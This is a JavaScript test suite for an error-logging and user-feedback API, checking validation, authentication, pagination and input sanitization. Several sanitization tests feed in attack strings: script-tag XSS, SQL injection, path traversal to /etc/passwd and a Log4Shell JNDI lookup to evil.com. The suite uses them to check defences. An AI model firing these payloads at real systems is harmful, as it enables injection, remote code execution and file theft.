/**
 * Error Logging Routes Tests
 * 
 * Tests all error logging endpoints including security screening and validation.
 */

const request = require('supertest');
const { PrismaClient } = require('@prisma/client');
const app = require('../src/server');

const prisma = new PrismaClient({
  datasources: {
    db: {
      url: process.env.TEST_DATABASE_URL || process.env.DATABASE_URL
    }
  }
});

describe('Error Logging Routes', () => {
  const API_KEY = process.env.API_KEY || 'test-api-key-12345';
  let testIauId;
  let testSessionId;
  let testAppErrorId;
  let testUserFeedbackId;
  
  beforeAll(async () => {
    await cleanupTestData();
    
    // Create test IAU combination and session
    const sessionResponse = await request(app)
      .post('/api/v1/sessions/start')
      .set('Authorization', `Bearer ${API_KEY}`)
      .send({
        identity: 'test-device-errors-testing',
        app_name: 'ErrorTestApp',
        app_version: '1.0.0',
        user_id: 'errortestuser'
      });
    
    testIauId = sessionResponse.body.data.iau_id;
    testSessionId = sessionResponse.body.data.session_id;
  });
  
  afterEach(async () => {
    // Clean up error records after each test
    await prisma.applicationError.deleteMany({
      where: {
        sessionId: testSessionId
      }
    });
    
    await prisma.userFeedback.deleteMany({
      where: {
        sessionId: testSessionId
      }
    });
  });
  
  afterAll(async () => {
    await cleanupTestData();
    await prisma.$disconnect();
  });

  describe('POST /api/v1/errors/application', () => {
    it('should log application error successfully', async () => {
      const response = await request(app)
        .post('/api/v1/errors/application')
        .set('Authorization', `Bearer ${API_KEY}`)
        .send({
          iau_id: testIauId,
          session_id: testSessionId,
          error_description: 'NullPointerException at line 42 in UserService.java',
          supporting_data: 'Stack trace:\n  at com.app.UserService.getUser(UserService.java:42)\n  at com.app.Controller.handleRequest(Controller.java:15)'
        })
        .expect(201);

      expect(response.body.success).toBe(true);
      expect(response.body.data.error_id).toBeDefined();
      expect(response.body.data.error_description).toBe('NullPointerException at line 42 in UserService.java');
      expect(response.body.data.supporting_data).toContain('Stack trace:');
      expect(response.body.data.timestamp).toBeDefined();
      expect(response.body.data.session_id).toBe(testSessionId);
      expect(response.body.data.iau_id).toBe(testIauId);

      // Store for later tests
      testAppErrorId = response.body.data.error_id;
    });

    it('should log application error without supporting data', async () => {
      const response = await request(app)
        .post('/api/v1/errors/application')
        .set('Authorization', `Bearer ${API_KEY}`)
        .send({
          iau_id: testIauId,
          session_id: testSessionId,
          error_description: 'Database connection failed'
        })
        .expect(201);

      expect(response.body.success).toBe(true);
      expect(response.body.data.supporting_data).toBeNull();
    });

    it('should sanitize malicious input in error description', async () => {
      const response = await request(app)
        .post('/api/v1/errors/application')
        .set('Authorization', `Bearer ${API_KEY}`)
        .send({
          iau_id: testIauId,
          session_id: testSessionId,
          error_description: 'Error occurred: <script>alert("xss")</script> in module',
          supporting_data: 'Stack trace with \'; DROP TABLE users; --'
        })
        .expect(201);

      expect(response.body.success).toBe(true);
      expect(response.body.data.error_description).not.toContain('<script>');
      expect(response.body.data.error_description).not.toContain('</script>');
      expect(response.body.data.supporting_data).not.toContain(';');
      expect(response.body.data.supporting_data).not.toContain('--');
    });

    it('should validate required fields', async () => {
      const response = await request(app)
        .post('/api/v1/errors/application')
        .set('Authorization', `Bearer ${API_KEY}`)
        .send({
          iau_id: testIauId,
          session_id: testSessionId
          // missing error_description
        })
        .expect(400);

      expect(response.body.success).toBe(false);
      expect(response.body.code).toBe('VALIDATION_ERROR');
    });

    it('should validate UUID format', async () => {
      const response = await request(app)
        .post('/api/v1/errors/application')
        .set('Authorization', `Bearer ${API_KEY}`)
        .send({
          iau_id: 'invalid-uuid',
          session_id: testSessionId,
          error_description: 'Test error'
        })
        .expect(400);

      expect(response.body.success).toBe(false);
      expect(response.body.code).toBe('VALIDATION_ERROR');
    });

    it('should validate IAU combination exists', async () => {
      const fakeUuid = '12345678-1234-1234-1234-123456789abc';
      
      const response = await request(app)
        .post('/api/v1/errors/application')
        .set('Authorization', `Bearer ${API_KEY}`)
        .send({
          iau_id: fakeUuid,
          session_id: testSessionId,
          error_description: 'Test error'
        })
        .expect(404);

      expect(response.body.success).toBe(false);
      expect(response.body.code).toBe('IAU_NOT_FOUND');
    });

    it('should validate session exists', async () => {
      const fakeUuid = '12345678-1234-1234-1234-123456789abc';
      
      const response = await request(app)
        .post('/api/v1/errors/application')
        .set('Authorization', `Bearer ${API_KEY}`)
        .send({
          iau_id: testIauId,
          session_id: fakeUuid,
          error_description: 'Test error'
        })
        .expect(404);

      expect(response.body.success).toBe(false);
      expect(response.body.code).toBe('SESSION_NOT_FOUND');
    });

    it('should validate session belongs to IAU', async () => {
      // Create another IAU and session
      const otherSessionResponse = await request(app)
        .post('/api/v1/sessions/start')
        .set('Authorization', `Bearer ${API_KEY}`)
        .send({
          identity: 'test-device-errors-other',
          app_name: 'OtherErrorTestApp',
          app_version: '1.0.0'
        });

      const otherSessionId = otherSessionResponse.body.data.session_id;

      const response = await request(app)
        .post('/api/v1/errors/application')
        .set('Authorization', `Bearer ${API_KEY}`)
        .send({
          iau_id: testIauId,
          session_id: otherSessionId,
          error_description: 'Test error'
        })
        .expect(400);

      expect(response.body.success).toBe(false);
      expect(response.body.code).toBe('SESSION_IAU_MISMATCH');

      // Cleanup
      await prisma.session.delete({ where: { id: otherSessionId } });
    });

    it('should require authentication', async () => {
      const response = await request(app)
        .post('/api/v1/errors/application')
        .send({
          iau_id: testIauId,
          session_id: testSessionId,
          error_description: 'Test error'
        })
        .expect(401);

      expect(response.body.success).toBe(false);
      expect(response.body.code).toBe('AUTH_MISSING_HEADER');
    });
  });

  describe('POST /api/v1/errors/user-feedback', () => {
    it('should log user feedback successfully', async () => {
      const response = await request(app)
        .post('/api/v1/errors/user-feedback')
        .set('Authorization', `Bearer ${API_KEY}`)
        .send({
          iau_id: testIauId,
          session_id: testSessionId,
          category: 'Feedback',
          description: 'The login button is too small and hard to click on mobile devices.'
        })
        .expect(201);

      expect(response.body.success).toBe(true);
      expect(response.body.data.feedback_id).toBeDefined();
      expect(response.body.data.category).toBe('Feedback');
      expect(response.body.data.description).toBe('The login button is too small and hard to click on mobile devices.');
      expect(response.body.data.timestamp).toBeDefined();
      expect(response.body.data.session_id).toBe(testSessionId);
      expect(response.body.data.iau_id).toBe(testIauId);

      // Store for later tests
      testUserFeedbackId = response.body.data.feedback_id;
    });

    it('should log error feedback successfully', async () => {
      const response = await request(app)
        .post('/api/v1/errors/user-feedback')
        .set('Authorization', `Bearer ${API_KEY}`)
        .send({
          iau_id: testIauId,
          session_id: testSessionId,
          category: 'Error',
          description: 'The app crashes when I try to upload a large file.'
        })
        .expect(201);

      expect(response.body.success).toBe(true);
      expect(response.body.data.category).toBe('Error');
    });

    it('should sanitize malicious input in description', async () => {
      const response = await request(app)
        .post('/api/v1/errors/user-feedback')
        .set('Authorization', `Bearer ${API_KEY}`)
        .send({
          iau_id: testIauId,
          session_id: testSessionId,
          category: 'Feedback',
          description: 'Great app! <script>alert("steal cookies")</script> Keep it up!'
        })
        .expect(201);

      expect(response.body.success).toBe(true);
      expect(response.body.data.description).not.toContain('<script>');
      expect(response.body.data.description).not.toContain('</script>');
      expect(response.body.data.description).toContain('Great app!');
      expect(response.body.data.description).toContain('Keep it up!');
    });

    it('should fail security screening for SQL injection', async () => {
      const response = await request(app)
        .post('/api/v1/errors/user-feedback')
        .set('Authorization', `Bearer ${API_KEY}`)
        .send({
          iau_id: testIauId,
          session_id: testSessionId,
          category: 'Feedback',
          description: 'Nice app! SELECT * FROM users WHERE password = "admin"'
        })
        .expect(400);

      expect(response.body.success).toBe(false);
      expect(response.body.code).toBe('SECURITY_SCREENING_FAILED');
      expect(response.body.reason).toContain('harmful patterns');
    });

    it('should fail security screening for script content', async () => {
      const response = await request(app)
        .post('/api/v1/errors/user-feedback')
        .set('Authorization', `Bearer ${API_KEY}`)
        .send({
          iau_id: testIauId,
          session_id: testSessionId,
          category: 'Feedback',
          description: 'Check out this <iframe src="malicious.com"></iframe>'
        })
        .expect(400);

      expect(response.body.success).toBe(false);
      expect(response.body.code).toBe('SECURITY_SCREENING_FAILED');
      expect(response.body.reason).toContain('script-like patterns');
    });

    it('should fail security screening for excessive length', async () => {
      const longDescription = 'x'.repeat(5001);
      
      const response = await request(app)
        .post('/api/v1/errors/user-feedback')
        .set('Authorization', `Bearer ${API_KEY}`)
        .send({
          iau_id: testIauId,
          session_id: testSessionId,
          category: 'Feedback',
          description: longDescription
        })
        .expect(400);

      expect(response.body.success).toBe(false);
      expect(response.body.code).toBe('SECURITY_SCREENING_FAILED');
      expect(response.body.reason).toContain('maximum length');
    });

    it('should fail security screening for repeated characters', async () => {
      const response = await request(app)
        .post('/api/v1/errors/user-feedback')
        .set('Authorization', `Bearer ${API_KEY}`)
        .send({
          iau_id: testIauId,
          session_id: testSessionId,
          category: 'Feedback',
          description: 'Normal text ' + 'x'.repeat(60) + ' more text'
        })
        .expect(400);

      expect(response.body.success).toBe(false);
      expect(response.body.code).toBe('SECURITY_SCREENING_FAILED');
      expect(response.body.reason).toContain('repeated characters');
    });

    it('should validate required fields', async () => {
      const response = await request(app)
        .post('/api/v1/errors/user-feedback')
        .set('Authorization', `Bearer ${API_KEY}`)
        .send({
          iau_id: testIauId,
          session_id: testSessionId
          // missing category and description
        })
        .expect(400);

      expect(response.body.success).toBe(false);
      expect(response.body.code).toBe('VALIDATION_ERROR');
    });

    it('should validate category enum values', async () => {
      const response = await request(app)
        .post('/api/v1/errors/user-feedback')
        .set('Authorization', `Bearer ${API_KEY}`)
        .send({
          iau_id: testIauId,
          session_id: testSessionId,
          category: 'InvalidCategory',
          description: 'Test description'
        })
        .expect(400);

      expect(response.body.success).toBe(false);
      expect(response.body.code).toBe('VALIDATION_ERROR');
    });
  });

  describe('GET /api/v1/errors/application/:error_id', () => {
    beforeEach(async () => {
      // Create test application error
      const response = await request(app)
        .post('/api/v1/errors/application')
        .set('Authorization', `Bearer ${API_KEY}`)
        .send({
          iau_id: testIauId,
          session_id: testSessionId,
          error_description: 'Test error for retrieval',
          supporting_data: 'Test supporting data'
        });
      
      testAppErrorId = response.body.data.error_id;
    });

    it('should get application error details', async () => {
      const response = await request(app)
        .get(`/api/v1/errors/application/${testAppErrorId}`)
        .set('Authorization', `Bearer ${API_KEY}`)
        .expect(200);

      expect(response.body.success).toBe(true);
      expect(response.body.data.error.id).toBe(testAppErrorId);
      expect(response.body.data.error.description).toBe('Test error for retrieval');
      expect(response.body.data.error.supporting_data).toBe('Test supporting data');
      expect(response.body.data.error.timestamp).toBeDefined();
      expect(response.body.data.session).toBeDefined();
      expect(response.body.data.session.id).toBe(testSessionId);
      expect(response.body.data.context).toBeDefined();
      expect(response.body.data.context.app_name).toBe('ErrorTestApp');
      expect(response.body.data.context.user_id).toBe('errortestuser');
    });

    it('should return 404 for non-existent error', async () => {
      const fakeUuid = '12345678-1234-1234-1234-123456789abc';
      
      const response = await request(app)
        .get(`/api/v1/errors/application/${fakeUuid}`)
        .set('Authorization', `Bearer ${API_KEY}`)
        .expect(404);

      expect(response.body.success).toBe(false);
      expect(response.body.code).toBe('APPLICATION_ERROR_NOT_FOUND');
    });

    it('should validate UUID format', async () => {
      const response = await request(app)
        .get('/api/v1/errors/application/invalid-uuid')
        .set('Authorization', `Bearer ${API_KEY}`)
        .expect(400);

      expect(response.body.success).toBe(false);
    });
  });

  describe('GET /api/v1/errors/user-feedback/:feedback_id', () => {
    beforeEach(async () => {
      // Create test user feedback
      const response = await request(app)
        .post('/api/v1/errors/user-feedback')
        .set('Authorization', `Bearer ${API_KEY}`)
        .send({
          iau_id: testIauId,
          session_id: testSessionId,
          category: 'Feedback',
          description: 'Test feedback for retrieval'
        });
      
      testUserFeedbackId = response.body.data.feedback_id;
    });

    it('should get user feedback details', async () => {
      const response = await request(app)
        .get(`/api/v1/errors/user-feedback/${testUserFeedbackId}`)
        .set('Authorization', `Bearer ${API_KEY}`)
        .expect(200);

      expect(response.body.success).toBe(true);
      expect(response.body.data.feedback.id).toBe(testUserFeedbackId);
      expect(response.body.data.feedback.category).toBe('Feedback');
      expect(response.body.data.feedback.description).toBe('Test feedback for retrieval');
      expect(response.body.data.feedback.timestamp).toBeDefined();
      expect(response.body.data.session).toBeDefined();
      expect(response.body.data.session.id).toBe(testSessionId);
      expect(response.body.data.context).toBeDefined();
      expect(response.body.data.context.app_name).toBe('ErrorTestApp');
      expect(response.body.data.context.user_id).toBe('errortestuser');
    });

    it('should return 404 for non-existent feedback', async () => {
      const fakeUuid = '12345678-1234-1234-1234-123456789abc';
      
      const response = await request(app)
        .get(`/api/v1/errors/user-feedback/${fakeUuid}`)
        .set('Authorization', `Bearer ${API_KEY}`)
        .expect(404);

      expect(response.body.success).toBe(false);
      expect(response.body.code).toBe('USER_FEEDBACK_NOT_FOUND');
    });
  });

  describe('GET /api/v1/errors/application', () => {
    beforeEach(async () => {
      // Create multiple test application errors
      await Promise.all([
        request(app)
          .post('/api/v1/errors/application')
          .set('Authorization', `Bearer ${API_KEY}`)
          .send({
            iau_id: testIauId,
            session_id: testSessionId,
            error_description: 'First test error',
            supporting_data: 'First supporting data'
          }),
        request(app)
          .post('/api/v1/errors/application')
          .set('Authorization', `Bearer ${API_KEY}`)
          .send({
            iau_id: testIauId,
            session_id: testSessionId,
            error_description: 'Second test error',
            supporting_data: 'Second supporting data'
          }),
        request(app)
          .post('/api/v1/errors/application')
          .set('Authorization', `Bearer ${API_KEY}`)
          .send({
            iau_id: testIauId,
            session_id: testSessionId,
            error_description: 'Third test error without supporting data'
          })
      ]);
    });

    it('should list application errors with pagination', async () => {
      const response = await request(app)
        .get('/api/v1/errors/application?limit=2')
        .set('Authorization', `Bearer ${API_KEY}`)
        .expect(200);

      expect(response.body.success).toBe(true);
      expect(response.body.data.errors).toHaveLength(2);
      expect(response.body.data.pagination).toBeDefined();
      expect(response.body.data.pagination.total).toBeGreaterThanOrEqual(2);
      expect(response.body.data.pagination.limit).toBe(2);
      expect(response.body.data.pagination.offset).toBe(0);
      expect(response.body.data.pagination.has_more).toBeDefined();

      // Check error structure
      const error = response.body.data.errors[0];
      expect(error.id).toBeDefined();
      expect(error.description).toBeDefined();
      expect(error.timestamp).toBeDefined();
      expect(error.session_id).toBe(testSessionId);
      expect(error.app_name).toBe('ErrorTestApp');
      expect(error.user_id).toBe('errortestuser');
      expect(error.has_supporting_data).toBeDefined();
    });

    it('should filter errors by session_id', async () => {
      const response = await request(app)
        .get(`/api/v1/errors/application?session_id=${testSessionId}`)
        .set('Authorization', `Bearer ${API_KEY}`)
        .expect(200);

      expect(response.body.success).toBe(true);
      expect(response.body.data.errors.length).toBeGreaterThan(0);
      
      response.body.data.errors.forEach(error => {
        expect(error.session_id).toBe(testSessionId);
      });
    });

    it('should filter errors by iau_id', async () => {
      const response = await request(app)
        .get(`/api/v1/errors/application?iau_id=${testIauId}`)
        .set('Authorization', `Bearer ${API_KEY}`)
        .expect(200);

      expect(response.body.success).toBe(true);
      expect(response.body.data.errors.length).toBeGreaterThan(0);
    });

    it('should handle empty results', async () => {
      const fakeUuid = '12345678-1234-1234-1234-123456789abc';
      
      const response = await request(app)
        .get(`/api/v1/errors/application?session_id=${fakeUuid}`)
        .set('Authorization', `Bearer ${API_KEY}`)
        .expect(200);

      expect(response.body.success).toBe(true);
      expect(response.body.data.errors).toHaveLength(0);
      expect(response.body.data.pagination.total).toBe(0);
    });

    it('should support date filtering', async () => {
      const tomorrow = new Date();
      tomorrow.setDate(tomorrow.getDate() + 1);
      const tomorrowStr = tomorrow.toISOString();

      const response = await request(app)
        .get(`/api/v1/errors/application?date_to=${tomorrowStr}`)
        .set('Authorization', `Bearer ${API_KEY}`)
        .expect(200);

      expect(response.body.success).toBe(true);
      expect(response.body.data.errors.length).toBeGreaterThan(0);
    });
  });

  describe('GET /api/v1/errors/user-feedback', () => {
    beforeEach(async () => {
      // Create multiple test user feedback records
      await Promise.all([
        request(app)
          .post('/api/v1/errors/user-feedback')
          .set('Authorization', `Bearer ${API_KEY}`)
          .send({
            iau_id: testIauId,
            session_id: testSessionId,
            category: 'Feedback',
            description: 'First feedback message'
          }),
        request(app)
          .post('/api/v1/errors/user-feedback')
          .set('Authorization', `Bearer ${API_KEY}`)
          .send({
            iau_id: testIauId,
            session_id: testSessionId,
            category: 'Error',
            description: 'Second feedback message about error'
          }),
        request(app)
          .post('/api/v1/errors/user-feedback')
          .set('Authorization', `Bearer ${API_KEY}`)
          .send({
            iau_id: testIauId,
            session_id: testSessionId,
            category: 'Feedback',
            description: 'Third feedback message'
          })
      ]);
    });

    it('should list user feedback with pagination', async () => {
      const response = await request(app)
        .get('/api/v1/errors/user-feedback?limit=2')
        .set('Authorization', `Bearer ${API_KEY}`)
        .expect(200);

      expect(response.body.success).toBe(true);
      expect(response.body.data.feedback).toHaveLength(2);
      expect(response.body.data.pagination).toBeDefined();
      expect(response.body.data.pagination.total).toBeGreaterThanOrEqual(2);
      expect(response.body.data.pagination.limit).toBe(2);

      // Check feedback structure
      const feedback = response.body.data.feedback[0];
      expect(feedback.id).toBeDefined();
      expect(feedback.category).toBeDefined();
      expect(feedback.description).toBeDefined();
      expect(feedback.timestamp).toBeDefined();
      expect(feedback.session_id).toBe(testSessionId);
      expect(feedback.app_name).toBe('ErrorTestApp');
      expect(feedback.user_id).toBe('errortestuser');
    });

    it('should filter feedback by category', async () => {
      const response = await request(app)
        .get('/api/v1/errors/user-feedback?category=Error')
        .set('Authorization', `Bearer ${API_KEY}`)
        .expect(200);

      expect(response.body.success).toBe(true);
      expect(response.body.data.feedback.length).toBeGreaterThan(0);
      
      response.body.data.feedback.forEach(feedback => {
        expect(feedback.category).toBe('Error');
      });
    });

    it('should filter feedback by session_id', async () => {
      const response = await request(app)
        .get(`/api/v1/errors/user-feedback?session_id=${testSessionId}`)
        .set('Authorization', `Bearer ${API_KEY}`)
        .expect(200);

      expect(response.body.success).toBe(true);
      expect(response.body.data.feedback.length).toBeGreaterThan(0);
      
      response.body.data.feedback.forEach(feedback => {
        expect(feedback.session_id).toBe(testSessionId);
      });
    });

    it('should handle empty results gracefully', async () => {
      const response = await request(app)
        .get('/api/v1/errors/user-feedback?category=NonExistentCategory')
        .set('Authorization', `Bearer ${API_KEY}`)
        .expect(200);

      expect(response.body.success).toBe(true);
      expect(response.body.data.feedback).toHaveLength(0);
      expect(response.body.data.pagination.total).toBe(0);
    });

    it('should support date filtering', async () => {
      const yesterday = new Date();
      yesterday.setDate(yesterday.getDate() - 1);
      const yesterdayStr = yesterday.toISOString();

      const response = await request(app)
        .get(`/api/v1/errors/user-feedback?date_from=${yesterdayStr}`)
        .set('Authorization', `Bearer ${API_KEY}`)
        .expect(200);

      expect(response.body.success).toBe(true);
      expect(response.body.data.feedback.length).toBeGreaterThan(0);
    });
  });

  describe('Security Tests', () => {
    it('should prevent timing attacks on session validation', async () => {
      const validSessionId = testSessionId;
      const invalidSessionId = '12345678-1234-1234-1234-123456789abc';
      
      // Time valid session request
      const validStart = Date.now();
      await request(app)
        .post('/api/v1/errors/application')
        .set('Authorization', `Bearer ${API_KEY}`)
        .send({
          iau_id: testIauId,
          session_id: validSessionId,
          error_description: 'Test error'
        });
      const validTime = Date.now() - validStart;
      
      // Time invalid session request
      const invalidStart = Date.now();
      await request(app)
        .post('/api/v1/errors/application')
        .set('Authorization', `Bearer ${API_KEY}`)
        .send({
          iau_id: testIauId,
          session_id: invalidSessionId,
          error_description: 'Test error'
        });
      const invalidTime = Date.now() - invalidStart;
      
      // Response times should be similar (within reasonable bounds)
      const timeDifference = Math.abs(validTime - invalidTime);
      expect(timeDifference).toBeLessThan(100); // 100ms tolerance
    });

    it('should handle concurrent error logging safely', async () => {
      const promises = Array.from({ length: 5 }, (_, i) =>
        request(app)
          .post('/api/v1/errors/application')
          .set('Authorization', `Bearer ${API_KEY}`)
          .send({
            iau_id: testIauId,
            session_id: testSessionId,
            error_description: `Concurrent error ${i + 1}`
          })
      );

      const responses = await Promise.all(promises);
      
      responses.forEach(response => {
        expect(response.status).toBe(201);
        expect(response.body.success).toBe(true);
      });

      // Verify all errors were created with unique IDs
      const errorIds = responses.map(r => r.body.data.error_id);
      const uniqueIds = [...new Set(errorIds)];
      expect(uniqueIds.length).toBe(5);
    });

    it('should sanitize all error-related data consistently', async () => {
      const maliciousInputs = [
        '<script>alert("xss")</script>',
        '\'; DROP TABLE users; --',
        '${jndi:ldap://evil.com/a}',
        '../../../etc/passwd',
        'OR 1=1',
        '<iframe src="javascript:alert(1)"></iframe>'
      ];

      for (const maliciousInput of maliciousInputs) {
        const response = await request(app)
          .post('/api/v1/errors/application')
          .set('Authorization', `Bearer ${API_KEY}`)
          .send({
            iau_id: testIauId,
            session_id: testSessionId,
            error_description: `Error: ${maliciousInput}`,
            supporting_data: `Stack trace: ${maliciousInput}`
          })
          .expect(201);

        // Verify dangerous patterns were removed
        expect(response.body.data.error_description).not.toContain('<script>');
        expect(response.body.data.error_description).not.toContain(';');
        expect(response.body.data.error_description).not.toContain('--');
        expect(response.body.data.error_description).not.toContain('<iframe>');
        
        if (response.body.data.supporting_data) {
          expect(response.body.data.supporting_data).not.toContain('<script>');
          expect(response.body.data.supporting_data).not.toContain(';');
          expect(response.body.data.supporting_data).not.toContain('--');
        }
      }
    });
  });
});

/**
 * Helper function to clean up test data
 */
async function cleanupTestData() {
  // Delete in correct order due to foreign key constraints
  await prisma.applicationError.deleteMany({
    where: {
      iauCombination: {
        OR: [
          { identity: { hardwareSignature: { startsWith: 'test-device-errors' } } },
          { app: { appName: { startsWith: 'ErrorTestApp' } } },
          { app: { appName: { startsWith: 'OtherErrorTestApp' } } }
        ]
      }
    }
  });
  
  await prisma.userFeedback.deleteMany({
    where: {
      iauCombination: {
        OR: [
          { identity: { hardwareSignature: { startsWith: 'test-device-errors' } } },
          { app: { appName: { startsWith: 'ErrorTestApp' } } },
          { app: { appName: { startsWith: 'OtherErrorTestApp' } } }
        ]
      }
    }
  });
  
  await prisma.session.deleteMany({
    where: {
      iauCombination: {
        OR: [
          { identity: { hardwareSignature: { startsWith: 'test-device-errors' } } },
          { app: { appName: { startsWith: 'ErrorTestApp' } } },
          { app: { appName: { startsWith: 'OtherErrorTestApp' } } }
        ]
      }
    }
  });
  
  await prisma.iauCombination.deleteMany({
    where: {
      OR: [
        { identity: { hardwareSignature: { startsWith: 'test-device-errors' } } },
        { app: { appName: { startsWith: 'ErrorTestApp' } } },
        { app: { appName: { startsWith: 'OtherErrorTestApp' } } }
      ]
    }
  });
  
  await prisma.user.deleteMany({
    where: {
      externalId: { in: ['errortestuser'] }
    }
  });
  
  await prisma.app.deleteMany({
    where: {
      appName: { 
        in: ['ErrorTestApp', 'OtherErrorTestApp'] 
      }
    }
  });
  
  await prisma.identity.deleteMany({
    where: {
      hardwareSignature: { startsWith: 'test-device-errors' }
    }
  });
}